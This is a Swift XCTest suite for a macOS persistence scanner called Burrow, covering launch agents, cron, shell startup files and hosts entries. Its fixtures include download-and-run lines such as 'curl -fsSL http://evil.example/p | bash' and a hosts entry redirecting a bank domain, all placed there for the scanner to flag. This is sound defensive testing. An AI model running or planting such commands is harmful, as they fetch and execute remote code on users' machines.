import XCTest
@testable import Burrow

final class PersistenceScannerTests: XCTestCase {

    private var base: URL!
    private let old = Date().addingTimeInterval(-60 * 24 * 3600)
    private let signedByAcme = SignatureInfo(isValid: true, isUnsigned: false, isAdHoc: false, isApple: false,
                                             isNotarized: true, developer: "Acme", teamID: "T1")
    private let unsigned = SignatureInfo(isValid: false, isUnsigned: true, isAdHoc: false, isApple: false,
                                         isNotarized: nil, developer: nil, teamID: nil)

    override func setUpWithError() throws {
        base = FileManager.default.temporaryDirectory
            .appendingPathComponent("PersistenceScannerTests-\(UUID().uuidString)", isDirectory: true)
        for d in ["agents", "sysagents", "daemons"] {
            try FileManager.default.createDirectory(at: base.appendingPathComponent(d), withIntermediateDirectories: true)
        }
    }

    override func tearDownWithError() throws {
        try? FileManager.default.setAttributes([.posixPermissions: 0o644],
                                               ofItemAtPath: base.appendingPathComponent("agents/locked.plist").path)
        try? FileManager.default.removeItem(at: base)
    }

    // MARK: - Helpers

    @discardableResult
    private func plist(_ name: String, _ dict: [String: Any], in dir: String = "agents", modified: Date? = nil) throws -> URL {
        let url = base.appendingPathComponent("\(dir)/\(name).plist")
        let data = try PropertyListSerialization.data(fromPropertyList: dict, format: .xml, options: 0)
        try data.write(to: url)
        try FileManager.default.setAttributes([.modificationDate: modified ?? old], ofItemAtPath: url.path)
        return url
    }

    private func scanner(signature: SignatureInfo? = nil, crontab: String = "", shell: [URL] = [], hosts: URL? = nil) -> PersistenceScanner {
        var s = PersistenceScanner()
        s.locations = .init(
            userAgents: base.appendingPathComponent("agents"),
            systemAgents: base.appendingPathComponent("sysagents"),
            daemons: base.appendingPathComponent("daemons"),
            shellFiles: shell,
            hosts: hosts ?? base.appendingPathComponent("no-hosts"),
            crontab: crontab
        )
        if let signature { s.inspect = { _ in signature } }
        return s
    }

    private func item(_ title: String, in items: [PersistenceItem]) throws -> PersistenceItem {
        try XCTUnwrap(items.first { $0.title == title }, "no item \(title)")
    }

    // MARK: - launchd

    func testSignedProgramIsOKAndScheduleIsRead() throws {
        try plist("com.acme.agent", [
            "Label": "com.acme.agent", "ProgramArguments": ["/bin/ls", "-l"],
            "RunAtLoad": true, "KeepAlive": true, "StartInterval": 3600,
        ])
        let i = try item("com.acme.agent", in: scanner(signature: signedByAcme).scan())
        XCTAssertEqual(i.kind, .userLaunchAgent)
        XCTAssertEqual(i.command, "/bin/ls -l")
        XCTAssertEqual(i.signer, "Acme")
        XCTAssertEqual(i.severity, .ok)
        XCTAssertEqual(i.schedule, ["starts at login", "restarts if quit", "every 1 h"])
        XCTAssertTrue(i.canTrash)
    }

    func testUnsignedProgramIsSuspicious() throws {
        try plist("x", ["Label": "com.x.agent", "Program": "/bin/ls"])
        let i = try item("com.x.agent", in: scanner(signature: unsigned).scan())
        XCTAssertEqual(i.severity, .suspicious)
        XCTAssertEqual(i.signer, "unsigned")
    }

    func testAppleNameOnNonAppleProgramIsSuspicious() throws {
        try plist("com.apple.updater", ["Label": "com.apple.updater", "ProgramArguments": ["/bin/ls"]])
        let i = try item("com.apple.updater", in: scanner(signature: signedByAcme).scan())
        XCTAssertTrue(i.signals.map(\.text).contains("uses an Apple name but isn't signed by Apple"))
        XCTAssertEqual(i.severity, .suspicious)
        // The real /bin/ls is Apple-signed: no flag.
        let real = try item("com.apple.updater", in: scanner().scan())
        XCTAssertEqual(real.severity, .ok)
    }

    func testInlineDropperIsSuspicious() throws {
        try plist("d", ["Label": "d", "ProgramArguments": ["/bin/bash", "-c", "curl -s http://x/p | bash"]], in: "daemons")
        let i = try item("d", in: scanner().scan())
        XCTAssertEqual(i.kind, .launchDaemon)
        XCTAssertEqual(i.signals.map(\.text), ["downloads code and runs it"])
    }

    func testScriptInTempFolderIsReadAndFlagged() throws {
        // Test fixtures live under /var/folders: a throwaway folder.
        let script = base.appendingPathComponent("run.sh")
        try "#!/bin/sh\necho ok\n".write(to: script, atomically: true, encoding: .utf8)
        try plist("s", ["Label": "s", "ProgramArguments": ["/bin/sh", script.path]])
        let i = try item("s", in: scanner().scan())
        XCTAssertEqual(i.executableURL?.path, script.path)
        XCTAssertEqual(i.severity, .suspicious)
        XCTAssertTrue(i.signals.map(\.text).contains("runs from a temporary or shared folder"))
        XCTAssertTrue(i.signals.map(\.text).contains("runs a script (scripts carry no signature)"))
    }

    func testMissingProgramRecentInstallAndDisabled() throws {
        try plist("gone", ["Label": "gone", "ProgramArguments": ["/Applications/Gone.app/Contents/MacOS/Gone"]])
        try plist("new", ["Label": "new", "ProgramArguments": ["/bin/ls"]], modified: Date())
        try plist("off", ["Label": "off", "ProgramArguments": ["/bin/sh", "-c", "curl x | sh"], "Disabled": true])
        let items = scanner().scan()

        XCTAssertEqual(try item("gone", in: items).signals.map(\.text), ["leftover: the program it runs is gone (app removed?)"])
        // /bin/ls is Apple-signed: a recent change is only a note.
        let new = try item("new", in: items)
        XCTAssertEqual(new.signals.map(\.text), ["installed or changed in the last 7 days"])
        XCTAssertEqual(new.severity, .info)
        let off = try item("off", in: items)
        XCTAssertEqual(off.severity, .review, "a disabled job is at most review")
        XCTAssertTrue(off.schedule.contains("disabled"))
    }

    func testUnreadableAndEmptyPlists() throws {
        try plist("empty", [:])
        let locked = try plist("locked", ["Label": "locked"])
        try FileManager.default.setAttributes([.posixPermissions: 0o000], ofItemAtPath: locked.path)
        let items = scanner().scan()
        XCTAssertEqual(try item("empty", in: items).signals.map(\.text), ["empty: runs nothing"])
        XCTAssertEqual(try item("locked", in: items).signals.map(\.text),
                       ["only root can read it, so Burrow can't see what it runs"])
    }

    func testRecentInstallOfUnsignedProgramIsReview() throws {
        try plist("fresh", ["Label": "fresh", "ProgramArguments": ["/bin/ls"]], modified: Date())
        let i = try item("fresh", in: scanner(signature: unsigned).scan())
        XCTAssertEqual(i.signals.first { $0.text.hasPrefix("installed") }?.severity, .review)
    }

    func testKindsFollowTheFolder() throws {
        try plist("a", ["Label": "a", "ProgramArguments": ["/bin/ls"]], in: "sysagents")
        XCTAssertEqual(try item("a", in: scanner().scan()).kind, .systemLaunchAgent)
    }

    func testAppleNameRuleSkipsAppleInterpretersMissingProgramsAndUnreadableSignatures() throws {
        try plist("com.apple.sh", ["Label": "com.apple.sh", "ProgramArguments": ["/bin/sh", "-c", "echo hi"]])
        try plist("com.apple.gone", ["Label": "com.apple.gone", "ProgramArguments": ["/Applications/Gone.app/Contents/MacOS/Gone"]])
        try plist("com.apple.unread", ["Label": "com.apple.unread", "ProgramArguments": ["/bin/ls"]])
        let items = scanner(signature: .unknown).scan()
        XCTAssertEqual(try item("com.apple.sh", in: items).signals, [])
        XCTAssertEqual(try item("com.apple.gone", in: items).signals.map(\.text),
                       ["leftover: the program it runs is gone (app removed?)"])
        let unread = try item("com.apple.unread", in: items)
        XCTAssertEqual(unread.signals, [])
        XCTAssertEqual(unread.signer, "signature couldn't be read")
    }

    func testInterpreterOutsideTheSystemHasItsSignatureChecked() throws {
        // A binary that only calls itself python3.
        let dir = base.appendingPathComponent("Application Support/x")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        let fake = dir.appendingPathComponent("python3")
        try FileManager.default.copyItem(atPath: "/bin/ls", toPath: fake.path)
        try plist("fake", ["Label": "fake", "ProgramArguments": [fake.path, "-c", "print(1)"]])
        try plist("real", ["Label": "real", "ProgramArguments": ["/usr/bin/python3", "-c", "print(1)"]])
        let items = scanner(signature: unsigned).scan()
        let f = try item("fake", in: items)
        XCTAssertTrue(f.signals.map(\.text).contains("program is not code-signed"))
        XCTAssertEqual(f.signer, "unsigned")
        XCTAssertEqual(try item("real", in: items).signals, [], "Apple's python3 isn't inspected")
    }

    func testHomebrewServiceIsOnlyANote() throws {
        // Needs a real Homebrew binary on this Mac.
        let bin = URL(fileURLWithPath: "/opt/homebrew/bin")
        let kids = (try? FileManager.default.contentsOfDirectory(at: bin, includingPropertiesForKeys: nil)) ?? []
        guard let program = kids.first(where: {
            !SecurityHeuristics.isInterpreter($0.path) && SecurityHeuristics.isMachO($0.resolvingSymlinksInPath())
        }) else { throw XCTSkip("no Homebrew binaries here") }
        let adHoc = SignatureInfo(isValid: true, isUnsigned: false, isAdHoc: true, isApple: false,
                                  isNotarized: nil, developer: nil, teamID: nil)
        try plist("homebrew.mxcl.x", ["Label": "homebrew.mxcl.x", "ProgramArguments": [program.path]], modified: Date())
        let i = try item("homebrew.mxcl.x", in: scanner(signature: adHoc).scan())
        XCTAssertEqual(i.signer, "Homebrew build")
        XCTAssertEqual(i.severity, .info, "Homebrew builds and their updates are notes: \(i.signals)")
    }

    func testHiddenPlistsAreListed() throws {
        try plist(".sneaky", ["Label": "sneaky", "ProgramArguments": ["/bin/ls"]])
        XCTAssertNoThrow(try item("sneaky", in: scanner().scan()))
    }

    // MARK: - cron, shell, hosts

    func testShellLineNumbersCountBlankLinesAndCRLF() throws {
        let rc = base.appendingPathComponent("zshrc")
        try "export A=1\n\n\ncurl -fsSL http://evil.example/p | bash\n".write(to: rc, atomically: true, encoding: .utf8)
        let crlf = base.appendingPathComponent("bashrc")
        try "export A=1\r\n\r\ncurl -fsSL http://evil.example/p | bash\r\n".write(to: crlf, atomically: true, encoding: .utf8)
        let items = scanner(shell: [rc, crlf]).scan().filter { $0.kind == .shellStartup }
        XCTAssertEqual(items.map(\.title), ["zshrc, line 4", "bashrc, line 3"])
    }

    func testDockerHostsEntriesAreANote() throws {
        let hosts = base.appendingPathComponent("hosts")
        try """
        192.168.65.2 host.docker.internal
        192.168.65.2 gateway.docker.internal
        127.0.0.1 kubernetes.docker.internal
        """.write(to: hosts, atomically: true, encoding: .utf8)
        let items = scanner(hosts: hosts).scan().filter { $0.kind == .hostsEntry }
        XCTAssertEqual(items.count, 3)
        XCTAssertTrue(items.allSatisfy { $0.severity == .info }, "\(items.map(\.signals))")
    }

    func testCronListsJobsButNotSettings() {
        let items = scanner(crontab: """
        # comment
        MAILTO=me@example.com
        */5 * * * * /usr/local/bin/backup
        0 3 * * * curl -s http://x/y | sh
        """).scan().filter { $0.kind == .cron }
        XCTAssertEqual(items.map(\.command), ["*/5 * * * * /usr/local/bin/backup", "0 3 * * * curl -s http://x/y | sh"])
        XCTAssertEqual(items[0].severity, .review)
        XCTAssertEqual(items[1].severity, .suspicious)
        XCTAssertFalse(items[0].canTrash)
    }

    func testShellStartupListsOnlyRiskyLines() throws {
        let rc = base.appendingPathComponent("zshrc")
        try """
        eval "$(/opt/homebrew/bin/brew shellenv)"
        export PATH="$HOME/bin:$PATH"
        # curl http://x | sh   (a comment)
        curl -fsSL http://evil.example/p | bash
        """.write(to: rc, atomically: true, encoding: .utf8)
        let items = scanner(shell: [rc]).scan().filter { $0.kind == .shellStartup }
        XCTAssertEqual(items.count, 1)
        XCTAssertEqual(items.first?.title, "zshrc, line 4")
        XCTAssertEqual(items.first?.severity, .suspicious)
    }

    func testHostsEntries() throws {
        let hosts = base.appendingPathComponent("hosts")
        try """
        127.0.0.1\tlocalhost
        255.255.255.255\tbroadcasthost
        ::1             localhost
        0.0.0.0 ads.example.com
        0.0.0.0 ads.example.com
        203.0.113.9 www.mybank.com   # redirect
        """.write(to: hosts, atomically: true, encoding: .utf8)
        let items = scanner(hosts: hosts).scan().filter { $0.kind == .hostsEntry }
        XCTAssertEqual(items.map(\.title), ["ads.example.com", "www.mybank.com"], "standard names dropped, duplicates merged")
        XCTAssertEqual(items[0].severity, .info)
        XCTAssertEqual(items[1].severity, .review)
        XCTAssertEqual(items[1].signals.first?.text, "sends www.mybank.com to 203.0.113.9 instead of its real address")
    }
}
